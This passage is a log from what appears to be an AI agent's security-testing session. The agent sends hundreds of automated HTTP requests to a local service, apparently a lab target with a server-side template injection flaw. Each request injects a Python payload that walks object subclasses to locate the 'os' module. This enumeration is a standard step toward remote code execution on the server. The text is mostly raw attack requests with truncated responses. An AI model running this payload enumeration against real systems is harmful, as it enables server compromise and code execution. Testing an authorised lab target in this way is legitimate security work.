GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[56].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4189834866.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #58 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[57].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[57].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 81ms
request #58 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[57].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2999711974.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #59 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[58].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[58].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 78ms
request #59 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[58].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2698367904.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #60 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[59].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[59].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 83ms
request #60 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[59].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1948354741.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #61 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[60].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[60].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 83ms
request #61 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[60].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3849584753.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #62 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[61].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[61].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 83ms
request #62 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[61].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-616668503.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #63 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[62].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[62].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 92ms
request #63 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[62].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-359429425.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #64 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[63].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[63].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 169ms
request #64 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[63].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3190278630.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #65 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[64].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[64].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 112ms
request #65 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[64].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3653123881.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #66 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[65].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[65].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 77ms
request #66 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[65].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-816354644.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #67 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[66].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[66].__init__.__globals__)*1
HTTPS: false
Status: 200
Size: 833 bytes
Duration: 80ms
request #67 packet (preview):
GET /amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[66].__init__.__globals__)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-77366812.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 13:18:00 GMT
Server

--- Request #68 ---
URL: http://127.0.0.1:32821/amortization?term=(%27os%27%20in%20().__class__.__base__.__subclasses__()[67].__init__.__globals__)*1
Path: /amortization?term=(%27os%27%20in%20().__class_
[info] ... (output truncated at 50000 bytes, see full results in saved file)
[info] multi-packet summary: requests=500, sent=500, responses=500, filtered=0, errors=0, status=map[200:500]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/20_do_http_request_scan_subclasses_os_0_499/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/20_do_http_request_scan_subclasses_os_0_499/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/20_do_http_request_scan_subclasses_os_0_499/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/20_do_http_request_scan_subclasses_os_0_499/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/20_do_http_request_scan_subclasses_os_0_499/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/20_do_http_request_scan_subclasses_os_0_499/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/20_do_http_request_scan_subclasses_os_0_499/manifest.json)
